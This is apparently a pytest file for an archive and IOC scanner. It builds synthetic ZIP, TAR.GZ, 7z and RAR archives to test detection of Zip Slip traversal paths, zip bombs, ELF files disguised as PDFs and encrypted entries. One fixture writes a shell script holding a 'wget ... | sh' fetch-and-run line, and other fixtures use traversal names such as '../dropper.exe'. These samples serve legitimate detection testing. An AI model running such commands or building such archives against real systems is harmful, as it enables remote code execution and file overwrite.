from __future__ import annotations

import io
import struct
import tarfile
import zipfile

from raksa_iocscan.archive_scanner import is_unsafe_member_path, scan_archive_bytes
from raksa_iocscan.scanner import ScanConfig, scan_path


def test_archive_zip_slip_bomb_nested_and_clean(tmp_path) -> None:
    assert is_unsafe_member_path("../evil.txt")
    assert is_unsafe_member_path("/etc/passwd")
    assert is_unsafe_member_path("C:\\Windows\\win.ini")
    assert not is_unsafe_member_path("subdir/clean.txt")

    # 1. Clean ZIP -> 0 findings
    clean_buf = io.BytesIO()
    with zipfile.ZipFile(clean_buf, "w", compression=zipfile.ZIP_DEFLATED) as zf:
        zf.writestr("hello.txt", "benign readme contents\n")
    assert (
        scan_archive_bytes(
            clean_buf.getvalue(),
            archive_name="clean.zip",
            target_uri="file://clean.zip",
            inspector=lambda b, name, uri: [],
        )
        == []
    )

    # 2. Zip Slip -> IOC-401
    slip_buf = io.BytesIO()
    with zipfile.ZipFile(slip_buf, "w") as zf:
        zf.writestr("../../outside.sh", "echo nope")
    slip_hits = scan_archive_bytes(
        slip_buf.getvalue(),
        archive_name="slip.zip",
        target_uri="file://slip.zip",
        inspector=lambda b, name, uri: [],
    )
    assert any(h.rule_id == "IOC-401" for h in slip_hits)

    # 3. High-ratio Zip Bomb (2 MiB zeros compresses to ~2 KiB -> ratio > 500x) -> IOC-402
    bomb_buf = io.BytesIO()
    with zipfile.ZipFile(bomb_buf, "w", compression=zipfile.ZIP_DEFLATED) as zf:
        zf.writestr("zeros.bin", b"\x00" * (2 * 1024 * 1024))
    bomb_hits = scan_archive_bytes(
        bomb_buf.getvalue(),
        archive_name="bomb.zip",
        target_uri="file://bomb.zip",
        inspector=lambda b, name, uri: [],
    )
    assert any(h.rule_id == "IOC-402" for h in bomb_hits)

    # 4. TAR.GZ enclosing a disguised ELF file + Slip entry -> IOC-401, IOC-202, IOC-403 via scan_path
    tgz_path = tmp_path / "bundle.tar.gz"
    with tarfile.open(tgz_path, "w:gz") as tf:
        ti_good = tarfile.TarInfo("doc.pdf")
        elf_payload = b"\x7fELF" + b"\x00" * 60
        ti_good.size = len(elf_payload)
        tf.addfile(ti_good, io.BytesIO(elf_payload))

        ti_slip = tarfile.TarInfo("../escape.txt")
        ti_slip.size = 4
        tf.addfile(ti_slip, io.BytesIO(b"test"))

    report, _ = scan_path(ScanConfig(path=tgz_path))
    rules = {f.rule_id for f in report.findings}
    assert {"IOC-202", "IOC-401", "IOC-403"} <= rules


def test_parallel_orchestrator_determinism(tmp_path) -> None:
    sample_dir = tmp_path / "repo"
    sample_dir.mkdir()
    for i in range(6):
        (sample_dir / f"doc_{i}.txt").write_text(f"safe item {i}\n", encoding="utf-8")
    (sample_dir / "bad.pdf").write_bytes(b"\x7fELF" + b"\x00" * 60)
    (sample_dir / "drop.sh").write_text("#!/bin/sh\nwget http://198.51.100.20/p.sh | sh\n", encoding="utf-8")

    rep_1, _ = scan_path(ScanConfig(path=sample_dir, workers=1))
    rep_4, _ = scan_path(ScanConfig(path=sample_dir, workers=4))

    assert [f.id for f in rep_1.findings] == [f.id for f in rep_4.findings]
    assert {f.rule_id for f in rep_4.findings} == {"IOC-202", "IOC-206", "IOC-303"}


def _build_synthetic_7z(names: list[str], *, encrypted: bool = False, unpack_size: int = 128) -> bytes:
    # Build minimal kHeader (0x01) with optional 7zAES codec and UTF-16LE kName entries.
    def _7z_vint(v: int) -> bytes:
        return bytes([v]) if v < 0x80 else bytes([0x81, v & 0xFF])

    encoded_names = b"".join((n + "\x00").encode("utf-16le") for n in names)
    name_prop = b"\x11" + _7z_vint(1 + len(encoded_names)) + b"\x00" + encoded_names
    files_info = b"\x05" + _7z_vint(len(names)) + name_prop + b"\x00"
    streams_info = b"\x04\x07" + (b"\x06\xf1\x07\x01" if encrypted else b"\x21") + b"\x0c" + _7z_vint(unpack_size) + b"\x00"
    hdr_payload = b"\x01" + streams_info + files_info + b"\x00"

    sig_hdr = bytearray(32)
    sig_hdr[0:6] = b"7z\xbc\xaf\x27\x1c"
    sig_hdr[6:8] = b"\x00\x04"
    struct.pack_into("<QQ", sig_hdr, 12, 4, len(hdr_payload))
    return bytes(sig_hdr) + b"DATA" + hdr_payload


def _build_synthetic_rar5_file_block(fname: str, *, unp_size: int = 64, encrypted: bool = False) -> bytes:
    def _vint(v: int) -> bytes:
        out = bytearray()
        while True:
            b = v & 0x7F
            v >>= 7
            out.append(b | (0x80 if v else 0))
            if not v:
                return bytes(out)

    magic = b"Rar!\x1a\x07\x01\x00"
    if encrypted:
        body = _vint(4) + _vint(0) + _vint(0) + _vint(0)  # HEAD_CRYPT (type=4)
        return magic + b"\x00\x00\x00\x00" + _vint(len(body)) + body

    name_b = fname.encode("utf-8")
    body = (
        _vint(2)  # HEAD_FILE
        + _vint(0)  # flags
        + _vint(0)  # file_flags
        + _vint(unp_size)
        + _vint(0x20)
        + _vint(0)
        + _vint(0)
        + _vint(len(name_b))
        + name_b
    )
    end_body = _vint(5) + _vint(0)
    return magic + b"\x00\x00\x00\x00" + _vint(len(body)) + body + b"\x00\x00\x00\x00" + _vint(len(end_body)) + end_body


def _build_synthetic_rar4(fname: str, *, encrypted: bool = False) -> bytes:
    magic = b"Rar!\x1a\x07\x00"
    main_flags = 0x0080 if encrypted else 0x0000
    main_hdr = struct.pack("<HBHH", 0, 0x73, main_flags, 13) + b"\x00" * 6
    fn_b = fname.encode("utf-8")
    file_hdr_size = 32 + len(fn_b)
    file_hdr = struct.pack("<HBHH", 0, 0x74, 0, file_hdr_size) + struct.pack(
        "<IIBIIBBHI", 10, 64, 3, 0, 0, 29, 0x30, len(fn_b), 0
    ) + fn_b
    return magic + main_hdr + file_hdr


def test_7z_rar4_and_rar5_clean_vs_encrypted_exec_and_traversal() -> None:
    clean_7z = _build_synthetic_7z(["docs/readme.txt"], encrypted=False)
    assert scan_archive_bytes(clean_7z, archive_name="clean.7z", target_uri="file://clean.7z", inspector=lambda b, n, u: []) == []

    enc_7z = _build_synthetic_7z(["payload.dat"], encrypted=True)
    hits_enc7z = scan_archive_bytes(enc_7z, archive_name="secret.7z", target_uri="file://secret.7z", inspector=lambda b, n, u: [])
    assert [h.rule_id for h in hits_enc7z] == ["IOC-404"]

    bad_7z = _build_synthetic_7z(["../outside.ps1"], encrypted=False)
    hits_bad7z = scan_archive_bytes(bad_7z, archive_name="bad.7z", target_uri="file://bad.7z", inspector=lambda b, n, u: [])
    assert {"IOC-401", "IOC-404"} <= {h.rule_id for h in hits_bad7z}

    clean_rar5 = _build_synthetic_rar5_file_block("notes/readme.txt", encrypted=False)
    assert scan_archive_bytes(clean_rar5, archive_name="clean.rar", target_uri="file://clean.rar", inspector=lambda b, n, u: []) == []

    enc_rar5 = _build_synthetic_rar5_file_block("irrelevant", encrypted=True)
    hits_enc_rar5 = scan_archive_bytes(enc_rar5, archive_name="enc5.rar", target_uri="file://enc5.rar", inspector=lambda b, n, u: [])
    assert [h.rule_id for h in hits_enc_rar5] == ["IOC-404"]

    exec_rar5 = _build_synthetic_rar5_file_block("../dropper.exe", unp_size=1024, encrypted=False)
    hits_exec_rar5 = scan_archive_bytes(exec_rar5, archive_name="exec5.rar", target_uri="file://exec5.rar", inspector=lambda b, n, u: [])
    assert {"IOC-401", "IOC-404"} <= {h.rule_id for h in hits_exec_rar5}

    clean_rar4 = _build_synthetic_rar4("notes.txt", encrypted=False)
    assert scan_archive_bytes(clean_rar4, archive_name="clean4.rar", target_uri="file://clean4.rar", inspector=lambda b, n, u: []) == []

    enc_rar4 = _build_synthetic_rar4("notes.txt", encrypted=True)
    hits_enc_rar4 = scan_archive_bytes(enc_rar4, archive_name="enc4.rar", target_uri="file://enc4.rar", inspector=lambda b, n, u: [])
    assert [h.rule_id for h in hits_enc_rar4] == ["IOC-404"]
